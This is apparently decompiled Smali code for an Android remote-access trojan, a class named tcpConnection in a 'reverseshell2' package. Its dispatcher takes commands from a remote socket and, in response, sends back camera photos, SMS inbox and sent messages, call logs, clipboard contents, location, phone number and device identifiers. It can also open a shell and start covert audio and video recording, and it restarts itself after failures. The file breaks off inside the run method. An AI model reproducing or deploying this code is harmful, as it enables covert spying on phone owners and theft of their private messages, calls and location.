.class public Lcom/example/reverseshell2/tcpConnection;
.super Ljava/lang/Thread;
.source "tcpConnection.java"


# static fields
.field static TAG:Ljava/lang/String; = "tcpConnectionClass"

.field public static out:Ljava/io/OutputStream;


# instance fields
.field private final activity:Landroid/app/Activity;

.field private final context:Landroid/content/Context;

.field private final functions:Lcom/example/reverseshell2/functions;

.field private final ipAddr:Lcom/example/reverseshell2/Payloads/ipAddr;

.field private final locationManager:Lcom/example/reverseshell2/Payloads/locationManager;

.field private final mPreview:Lcom/example/reverseshell2/Payloads/CameraPreview;

.field private final readCallLogs:Lcom/example/reverseshell2/Payloads/readCallLogs;

.field private final readSMS:Lcom/example/reverseshell2/Payloads/readSMS;

.field private final shell:Lcom/example/reverseshell2/Payloads/newShell;

.field private final ui:Landroid/os/Handler;

.field private final vibrate:Lcom/example/reverseshell2/Payloads/vibrate;


# direct methods
.method public static synthetic $r8$lambda$vwWGaXmw8eCgK-e2ggbsG470t8M(Lcom/example/reverseshell2/tcpConnection;)V
    .locals 0

    invoke-direct {p0}, Lcom/example/reverseshell2/tcpConnection;->lambda$restart$0()V

    return-void
.end method

.method static constructor <clinit>()V
    .locals 0

    return-void
.end method

.method public constructor <init>(Landroid/content/Context;)V
    .locals 2

    .line 50
    invoke-direct {p0}, Ljava/lang/Thread;-><init>()V

    .line 40
    new-instance v0, Lcom/example/reverseshell2/Payloads/ipAddr;

    invoke-direct {v0}, Lcom/example/reverseshell2/Payloads/ipAddr;-><init>()V

    iput-object v0, p0, Lcom/example/reverseshell2/tcpConnection;->ipAddr:Lcom/example/reverseshell2/Payloads/ipAddr;

    .line 46
    new-instance v0, Landroid/os/Handler;

    invoke-static {}, Landroid/os/Looper;->getMainLooper()Landroid/os/Looper;

    move-result-object v1

    invoke-direct {v0, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    iput-object v0, p0, Lcom/example/reverseshell2/tcpConnection;->ui:Landroid/os/Handler;

    .line 51
    invoke-virtual {p1}, Landroid/content/Context;->getApplicationContext()Landroid/content/Context;

    move-result-object v0

    iput-object v0, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    .line 52
    instance-of v1, p1, Landroid/app/Activity;

    if-eqz v1, :cond_0

    check-cast p1, Landroid/app/Activity;

    goto :goto_0

    :cond_0
    const/4 p1, 0x0

    :goto_0
    iput-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->activity:Landroid/app/Activity;

    .line 53
    new-instance p1, Lcom/example/reverseshell2/functions;

    invoke-direct {p1, v0}, Lcom/example/reverseshell2/functions;-><init>(Landroid/content/Context;)V

    iput-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->functions:Lcom/example/reverseshell2/functions;

    .line 54
    new-instance p1, Lcom/example/reverseshell2/Payloads/CameraPreview;

    invoke-direct {p1, v0}, Lcom/example/reverseshell2/Payloads/CameraPreview;-><init>(Landroid/content/Context;)V

    iput-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->mPreview:Lcom/example/reverseshell2/Payloads/CameraPreview;

    .line 55
    new-instance p1, Lcom/example/reverseshell2/Payloads/vibrate;

    invoke-direct {p1, v0}, Lcom/example/reverseshell2/Payloads/vibrate;-><init>(Landroid/content/Context;)V

    iput-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->vibrate:Lcom/example/reverseshell2/Payloads/vibrate;

    .line 56
    new-instance p1, Lcom/example/reverseshell2/Payloads/readSMS;

    invoke-direct {p1, v0}, Lcom/example/reverseshell2/Payloads/readSMS;-><init>(Landroid/content/Context;)V

    iput-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->readSMS:Lcom/example/reverseshell2/Payloads/readSMS;

    .line 57
    new-instance p1, Lcom/example/reverseshell2/Payloads/locationManager;

    invoke-direct {p1, v0}, Lcom/example/reverseshell2/Payloads/locationManager;-><init>(Landroid/content/Context;)V

    iput-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->locationManager:Lcom/example/reverseshell2/Payloads/locationManager;

    .line 58
    new-instance p1, Lcom/example/reverseshell2/Payloads/readCallLogs;

    invoke-direct {p1, v0}, Lcom/example/reverseshell2/Payloads/readCallLogs;-><init>(Landroid/content/Context;)V

    iput-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->readCallLogs:Lcom/example/reverseshell2/Payloads/readCallLogs;

    .line 59
    new-instance p1, Lcom/example/reverseshell2/Payloads/newShell;

    invoke-direct {p1, v0}, Lcom/example/reverseshell2/Payloads/newShell;-><init>(Landroid/content/Context;)V

    iput-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->shell:Lcom/example/reverseshell2/Payloads/newShell;

    return-void
.end method

.method private dispatch(Ljava/lang/String;Ljava/net/Socket;)V
    .locals 8
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/lang/Exception;
        }
    .end annotation

    .line 123
    const-string v0, "camList"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    const-string v1, "UTF-8"

    if-eqz v0, :cond_0

    .line 124
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->functions:Lcom/example/reverseshell2/functions;

    invoke-virtual {p2}, Lcom/example/reverseshell2/functions;->get_numberOfCameras()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 125
    :cond_0
    const-string v0, "takepic \\d"

    invoke-virtual {p1, v0}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result v0

    const-string v2, " "

    const/4 v3, 0x1

    if-eqz v0, :cond_2

    .line 126
    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->activity:Landroid/app/Activity;

    if-eqz p2, :cond_1

    .line 127
    iget-object v0, p0, Lcom/example/reverseshell2/tcpConnection;->functions:Lcom/example/reverseshell2/functions;

    invoke-virtual {v0, p2}, Lcom/example/reverseshell2/functions;->getScreenUp(Landroid/app/Activity;)V

    .line 129
    :cond_1
    invoke-virtual {p1, v2}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object p1

    .line 131
    :try_start_0
    sget-object p2, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string v0, "IMAGE\n"

    invoke-virtual {v0, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object v0

    invoke-virtual {p2, v0}, Ljava/io/OutputStream;->write([B)V

    .line 132
    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->mPreview:Lcom/example/reverseshell2/Payloads/CameraPreview;

    aget-object p1, p1, v3

    invoke-static {p1}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result p1

    sget-object v0, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    invoke-virtual {p2, p1, v0}, Lcom/example/reverseshell2/Payloads/CameraPreview;->startUp(ILjava/io/OutputStream;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    :catch_0
    move-exception p1

    .line 134
    invoke-virtual {p1}, Ljava/lang/Exception;->printStackTrace()V

    .line 135
    iget-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->functions:Lcom/example/reverseshell2/functions;

    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    invoke-virtual {p1, p2}, Lcom/example/reverseshell2/functions;->jobScheduler(Landroid/content/Context;)V

    :goto_0
    return-void

    .line 137
    :cond_2
    const-string v0, "shell"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_3

    .line 138
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string v0, "SHELL"

    invoke-virtual {v0, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object v0

    invoke-virtual {p1, v0}, Ljava/io/OutputStream;->write([B)V

    .line 139
    iget-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->shell:Lcom/example/reverseshell2/Payloads/newShell;

    sget-object v0, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    invoke-virtual {p1, p2, v0}, Lcom/example/reverseshell2/Payloads/newShell;->executeShell(Ljava/net/Socket;Ljava/io/OutputStream;)V

    return-void

    .line 140
    :cond_3
    const-string p2, "getClipData"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    const-string v0, "\n"

    if-eqz p2, :cond_5

    .line 141
    iget-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->functions:Lcom/example/reverseshell2/functions;

    invoke-virtual {p1}, Lcom/example/reverseshell2/functions;->readFromClipboard()Ljava/lang/String;

    move-result-object p1

    .line 142
    sget-object p2, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    if-eqz p1, :cond_4

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    goto :goto_1

    :cond_4
    const-string p1, "No Clipboard Data Present\n"

    :goto_1
    invoke-virtual {p1, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 143
    :cond_5
    const-string p2, "deviceInfo"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_6

    .line 144
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->functions:Lcom/example/reverseshell2/functions;

    invoke-virtual {p2}, Lcom/example/reverseshell2/functions;->deviceInfo()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p2}, Ljava/lang/String;->getBytes()[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 145
    :cond_6
    const-string p2, "help"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_7

    .line 146
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string p2, "help\n"

    invoke-virtual {p2}, Ljava/lang/String;->getBytes()[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 147
    :cond_7
    const-string p2, "clear"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_8

    .line 148
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string p2, "Hello there, welcome to reverse shell \n"

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 149
    :cond_8
    const-string p2, "getSimDetails"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_9

    .line 150
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    iget-object v2, p0, Lcom/example/reverseshell2/tcpConnection;->functions:Lcom/example/reverseshell2/functions;

    iget-object v3, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    invoke-virtual {v2, v3}, Lcom/example/reverseshell2/functions;->getPhoneNumber(Landroid/content/Context;)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {p2, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 151
    :cond_9
    const-string p2, "getIP"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_a

    .line 152
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    new-instance p2, Ljava/lang/StringBuilder;

    const-string v2, "Device Ip: "

    invoke-direct {p2, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {v3}, Lcom/example/reverseshell2/Payloads/ipAddr;->getIPAddress(Z)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {p2, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 153
    :cond_a
    const-string p2, "vibrate \\d"

    invoke-virtual {p1, p2}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result p2

    if-eqz p2, :cond_b

    .line 154
    invoke-virtual {p1, v2}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object p1

    .line 155
    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->vibrate:Lcom/example/reverseshell2/Payloads/vibrate;

    aget-object v0, p1, v3

    invoke-static {v0}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v0

    invoke-virtual {p2, v0}, Lcom/example/reverseshell2/Payloads/vibrate;->vib(I)V

    .line 156
    sget-object p2, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v2, "Vibrating "

    invoke-direct {v0, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    aget-object p1, p1, v3

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, " time successful.\n"

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p1, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 157
    :cond_b
    const-string p2, "getSMS "

    invoke-virtual {p1, p2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p2

    const-string v4, "END123\n"

    if-eqz p2, :cond_e

    .line 158
    invoke-virtual {p1, v2}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object p1

    .line 159
    aget-object p2, p1, v3

    const-string v0, "inbox"

    invoke-virtual {p2, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_c

    .line 160
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string p2, "readSMS inbox\n"

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    .line 161
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->readSMS:Lcom/example/reverseshell2/Payloads/readSMS;

    invoke-virtual {p2, v0}, Lcom/example/reverseshell2/Payloads/readSMS;->readSMSBox(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    goto :goto_2

    .line 162
    :cond_c
    aget-object p1, p1, v3

    const-string p2, "sent"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_d

    .line 163
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string v0, "readSMS sent\n"

    invoke-virtual {v0, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object v0

    invoke-virtual {p1, v0}, Ljava/io/OutputStream;->write([B)V

    .line 164
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    iget-object v0, p0, Lcom/example/reverseshell2/tcpConnection;->readSMS:Lcom/example/reverseshell2/Payloads/readSMS;

    invoke-virtual {v0, p2}, Lcom/example/reverseshell2/Payloads/readSMS;->readSMSBox(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    goto :goto_2

    .line 166
    :cond_d
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string p2, "readSMS null\n"

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    .line 167
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string p2, "Wrong Command\n"

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    .line 169
    :goto_2
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    invoke-virtual {v4, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 170
    :cond_e
    const-string p2, "getLocation"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_f

    .line 171
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string p2, "getLocation\n"

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    .line 172
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->locationManager:Lcom/example/reverseshell2/Payloads/locationManager;

    invoke-virtual {p2}, Lcom/example/reverseshell2/Payloads/locationManager;->getLocation()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    .line 173
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    invoke-virtual {v0, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    .line 174
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    invoke-virtual {v4, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 175
    :cond_f
    const-string p2, "startAudio"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    const-string v5, "startFore"

    const-string v6, "ins"

    if-eqz p2, :cond_10

    .line 176
    new-instance p1, Landroid/content/Intent;

    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    const-class v0, Lcom/example/reverseshell2/Payloads/audioManager;

    invoke-direct {p1, p2, v0}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 177
    invoke-virtual {p1, v6, v5}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Ljava/lang/String;)Landroid/content/Intent;

    .line 178
    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    invoke-static {p2, p1}, Landroidx/core/content/ContextCompat;->startForegroundService(Landroid/content/Context;Landroid/content/Intent;)V

    return-void

    .line 179
    :cond_10
    const-string p2, "stopAudio"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    const-string v7, "stopFore"

    if-eqz p2, :cond_11

    .line 180
    new-instance p1, Landroid/content/Intent;

    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    const-class v0, Lcom/example/reverseshell2/Payloads/audioManager;

    invoke-direct {p1, p2, v0}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 181
    invoke-virtual {p1, v6, v7}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Ljava/lang/String;)Landroid/content/Intent;

    .line 182
    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    invoke-static {p2, p1}, Landroidx/core/content/ContextCompat;->startForegroundService(Landroid/content/Context;Landroid/content/Intent;)V

    return-void

    .line 183
    :cond_11
    const-string p2, "startVideo \\d"

    invoke-virtual {p1, p2}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result p2

    if-eqz p2, :cond_12

    .line 184
    invoke-virtual {p1, v2}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object p1

    .line 185
    new-instance p2, Landroid/content/Intent;

    iget-object v0, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    const-class v1, Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-direct {p2, v0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 186
    invoke-virtual {p2, v6, v5}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Ljava/lang/String;)Landroid/content/Intent;

    .line 187
    const-string v0, "cameraid"

    aget-object p1, p1, v3

    invoke-virtual {p2, v0, p1}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Ljava/lang/String;)Landroid/content/Intent;

    .line 188
    iget-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    invoke-static {p1, p2}, Landroidx/core/content/ContextCompat;->startForegroundService(Landroid/content/Context;Landroid/content/Intent;)V

    return-void

    .line 189
    :cond_12
    const-string p2, "stopVideo"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_13

    .line 190
    new-instance p1, Landroid/content/Intent;

    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    const-class v0, Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-direct {p1, p2, v0}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 191
    invoke-virtual {p1, v6, v7}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Ljava/lang/String;)Landroid/content/Intent;

    .line 192
    iget-object p2, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    invoke-static {p2, p1}, Landroidx/core/content/ContextCompat;->startForegroundService(Landroid/content/Context;Landroid/content/Intent;)V

    return-void

    .line 193
    :cond_13
    const-string p2, "getCallLogs"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_15

    .line 194
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string p2, "callLogs\n"

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    .line 195
    iget-object p1, p0, Lcom/example/reverseshell2/tcpConnection;->readCallLogs:Lcom/example/reverseshell2/Payloads/readCallLogs;

    invoke-virtual {p1}, Lcom/example/reverseshell2/Payloads/readCallLogs;->readLogs()Ljava/lang/String;

    move-result-object p1

    if-nez p1, :cond_14

    .line 197
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string p2, "No call logs found on the device\n"

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    goto :goto_3

    .line 199
    :cond_14
    sget-object p2, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    invoke-virtual {p1, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/io/OutputStream;->write([B)V

    .line 201
    :goto_3
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    invoke-virtual {v4, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 202
    :cond_15
    const-string p2, "getMACAddress"

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_16

    .line 203
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    const/4 v2, 0x0

    invoke-static {v2}, Lcom/example/reverseshell2/Payloads/ipAddr;->getMACAddress(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {p2, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    return-void

    .line 205
    :cond_16
    sget-object p1, Lcom/example/reverseshell2/tcpConnection;->out:Ljava/io/OutputStream;

    const-string p2, "Unknown Command \n"

    invoke-virtual {p2, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/io/OutputStream;->write([B)V

    return-void
.end method

.method private synthetic lambda$restart$0()V
    .locals 3

    .line 65
    :try_start_0
    new-instance v0, Lcom/example/reverseshell2/tcpConnection;

    iget-object v1, p0, Lcom/example/reverseshell2/tcpConnection;->context:Landroid/content/Context;

    invoke-direct {v0, v1}, Lcom/example/reverseshell2/tcpConnection;-><init>(Landroid/content/Context;)V

    invoke-virtual {v0}, Lcom/example/reverseshell2/tcpConnection;->start()V
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    return-void

    :catchall_0
    move-exception v0

    .line 67
    sget-object v1, Lcom/example/reverseshell2/tcpConnection;->TAG:Ljava/lang/String;

    const-string v2, "restart failed"

    invoke-static {v1, v2, v0}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I

    return-void
.end method

.method private restart()V
    .locals 2

    .line 63
    iget-object v0, p0, Lcom/example/reverseshell2/tcpConnection;->ui:Landroid/os/Handler;

    new-instance v1, Lcom/example/reverseshell2/tcpConnection$$ExternalSyntheticLambda0;

    invoke-direct {v1, p0}, Lcom/example/reverseshell2/tcpConnection$$ExternalSyntheticLambda0;-><init>(Lcom/example/reverseshell2/tcpConnection;)V

    invoke-virtual {v0, v1}, Landroid/os/Handler;->post(Ljava/lang/Runnable;)Z

    return-void
.end method


# virtual methods
.method public run()V
    .locals 5

    .line 77
    :cond_0
    :goto_0
    :try_start_0
    sget-object v0, Lcom/example/reverseshell2/tcpConnection;->TAG:Ljava/lang/String;

    const-string v1, "trying"

    invoke-static {v0, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 78
    new-instance v0, Ljava/net/Socket;

    invoke-direct {v0}, Ljava/net/Socket;-><init>()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_3

    .line 80
    :try_start_1
